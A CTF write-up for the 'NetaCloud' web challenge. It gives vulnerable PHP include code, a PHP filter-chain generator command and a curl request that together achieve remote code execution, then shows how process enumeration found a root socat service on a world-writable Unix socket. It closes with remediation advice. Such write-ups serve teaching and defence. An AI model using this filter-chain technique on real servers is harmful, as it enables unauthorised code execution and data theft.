---
layout: default
title: "NetaCloud — CTF Technical Writeup"
---

# NetaCloud — CTF Technical Writeup

**Category:** Web | **Difficulty:** Hard
**Points:** 792

> **Public edition:** The final flag value and any single command that prints it directly are intentionally withheld. The investigation, explanations, and supporting commands are retained.

> This report documents the investigation path, the confirmed weaknesses, the exploitation chain, and the final flag retrieval. Secrets such as the recovered administrator token and database password are intentionally omitted from this writeup.

## 1. Challenge Overview

NetaCloud presented an internal platform console with a public documentation viewer and a server-side theme renderer. The objective was to identify a route from the exposed PHP functionality to the challenge flag. The key was to connect several individually small observations: an unsafe include, an authenticated filter renderer, process metadata, and a local socket service.

## 2. Initial Source Review

The public viewer accepted a `doc` parameter and included the requested PHP file with a `.php` suffix. The relevant logic was:

```php
$doc = isset($_GET["doc"]) ? $_GET["doc"] : "about";
if (stripos($doc, "iconv") !== false) {
    http_response_code(400);
    exit;
}
include($doc . ".php");
```

This indicated an unsafe file-include surface. The public viewer also blocked requests containing the string `iconv`, suggesting that stream-filter abuse was anticipated and partially restricted there.

## 3. Authenticated Theme Renderer

Reviewing the application source revealed a separate endpoint, `/app/render.php`. It checked an administrator token and required the `template` parameter to begin with `php://filter/`, then passed the resulting value to `include()`.

```php
if (!is_string($token) || $token !== $ADMIN_TOKEN) {
    http_response_code(403);
    exit;
}
if (!is_string($tpl) || strncmp($tpl, "php://filter/", 13) !== 0) {
    http_response_code(400);
    exit;
}
include($tpl);
```

The token was recovered during the source review. The renderer did not apply the public viewer's `iconv` substring restriction. This made it possible to use a generated PHP filter chain as an execution primitive.

## 4. PHP Filter-Chain Code Execution

The Synacktiv `php_filter_chain_generator.py` utility was used to generate filter chains that transform an encoded PHP payload into executable PHP source. A harmless test payload was used first to verify execution:

```bash
python php_filter_chain_generator.py --chain '<?php echo "NC_OK"; ?>' > test_chain.txt
```

The generated chain was then supplied to the authenticated renderer as the `tpl` parameter. The response contained `NC_OK`, confirming server-side PHP code execution. The same technique was used for subsequent diagnostic payloads.

For this challenge, the general execution pattern was:

```fish
set chain (tail -n 1 test_chain.txt)
set tpl "$chain/resource=php://temp"

curl --max-time 30 -sS -G "$target/render.php" \
  --data-urlencode "token=$token" \
  --data-urlencode "tpl=$tpl" \
  -o result.txt
```

> The commands above use fish-shell syntax. The sensitive token is represented by the variable `$token` and is not reproduced in this report.

## 5. Environment and Permission Enumeration

After confirming code execution, the investigation used short PHP payloads to inspect the runtime environment. The relevant findings were:

| Observation | Result |
|---|---|
| PHP runtime | PHP 8.2.35 |
| Operating system | Debian 12 (Bookworm) |
| PHP worker identity | UID/GID 33 (www-data) |
| Flag file | `/flag.txt` exists; owner root, mode 0400 |
| PHP worker capabilities | No effective capabilities |
| PID 1 | Root-owned `su` wrapper launching PHP as www-data |

Direct reads of `/flag.txt` failed because the PHP worker ran as UID 33 while the file was owned by root with mode 0400. Attempts to inspect protected PID 1 metadata such as `/proc/1/environ` were also denied. Rather than repeatedly probing protected procfs entries, the process tree was enumerated.

## 6. Discovering the Root-Owned Flag Service

Reading `/proc/1/task/1/children` revealed two direct child processes: PIDs 10 and 11. PID 11 was the PHP worker. PID 10 was the important discovery. Its command line was:

```
socat UNIX-LISTEN:/run/flag.sock,fork,mode=0666 SYSTEM:[root-only flag read command withheld]
```

PID 10 was running as UID 0 and had effective capabilities. The command showed that `socat` was listening on a Unix-domain socket at `/run/flag.sock`, with socket mode `0666`, and that each accepted connection executed `cat /flag.txt` as the root-owned service process.

A PHP check confirmed that the socket path existed and was accessible to the PHP worker:

```php
<?php
echo base64_encode(
    "EXISTS=" . (file_exists("/run/flag.sock") ? "yes" : "no") .
    "\nREADABLE=" . (is_readable("/run/flag.sock") ? "yes" : "no")
);
?>
```

The response decoded to `EXISTS=yes` and `READABLE=yes`. This was the decisive clue: the challenge provided a local service that could read the protected flag on behalf of the connecting client.

## 7. Connecting to the Unix Socket

PHP's `stream_socket_client()` supports Unix-domain sockets. The final payload connected to the exposed socket, read the service response, and Base64-encoded the result so that the output could be reliably extracted from the filter-chain response:

The final payload reaches the local Unix-domain socket at `/run/flag.sock`, reads the service response, and encodes it for transport through the vulnerable response path. Determine the socket protocol and reproduce the interaction with your own minimal client. The ready-made socket reader is omitted.

The generated filter chain was submitted to the authenticated renderer. The returned Base64 data decoded to the final value; that output is intentionally withheld.

## 8. Final Result

```
[flag withheld]
```

## 9. Exploitation Chain Summary

| Step | Action | Result |
|---|---|---|
| 1 | Review public documentation viewer | Identified unsafe PHP include |
| 2 | Review application source | Found token-protected filter renderer |
| 3 | Recover administrator token | Gained access to renderer |
| 4 | Generate PHP filter chain | Confirmed PHP code execution |
| 5 | Enumerate process tree | Found root-owned socat process |
| 6 | Inspect socat command line | Discovered `/run/flag.sock` |
| 7 | Connect with PHP socket client | Retrieved flag from root service |

## 10. Root Cause and Security Lessons

**Unsafe inclusion:** Including a user-controlled path is dangerous even when a basic substring denylist is present. Use strict allowlists of known document identifiers and map them to fixed files.

**Dangerous server-side renderer:** Passing user-controlled stream-wrapper input to `include()` creates a code-execution risk. Theme rendering should use a safe template engine and never accept arbitrary PHP stream wrappers.

**Secret exposure:** An administrator token stored in an application-readable source/configuration file can turn a restricted endpoint into an exploitable one if the file is disclosed through another weakness. Keep secrets outside the web root and apply least privilege.

**Overpowered local service:** The root-owned `socat` listener exposed a world-accessible Unix socket and returned the contents of a root-only file. A local socket's permissions are an access-control boundary; exposing a privileged file-reading service to all local users defeats the file's restrictive mode.

**Recommended fixes:** Remove arbitrary includes; avoid including attacker-controlled stream wrappers; rotate exposed credentials; run web workers and helper services with separate, minimal privileges; restrict socket permissions to a dedicated group; and avoid privileged helpers that return sensitive files without authorization.

## 11. Evidence Files

Useful local artifacts produced during the solve included the generated PHP filter chains and their captured responses, notably `pid1_chain.txt`, `pid10_chain.txt`, `socket_check_chain.txt`, `flag_socket_chain.txt`, and `flag_socket_result.txt`.
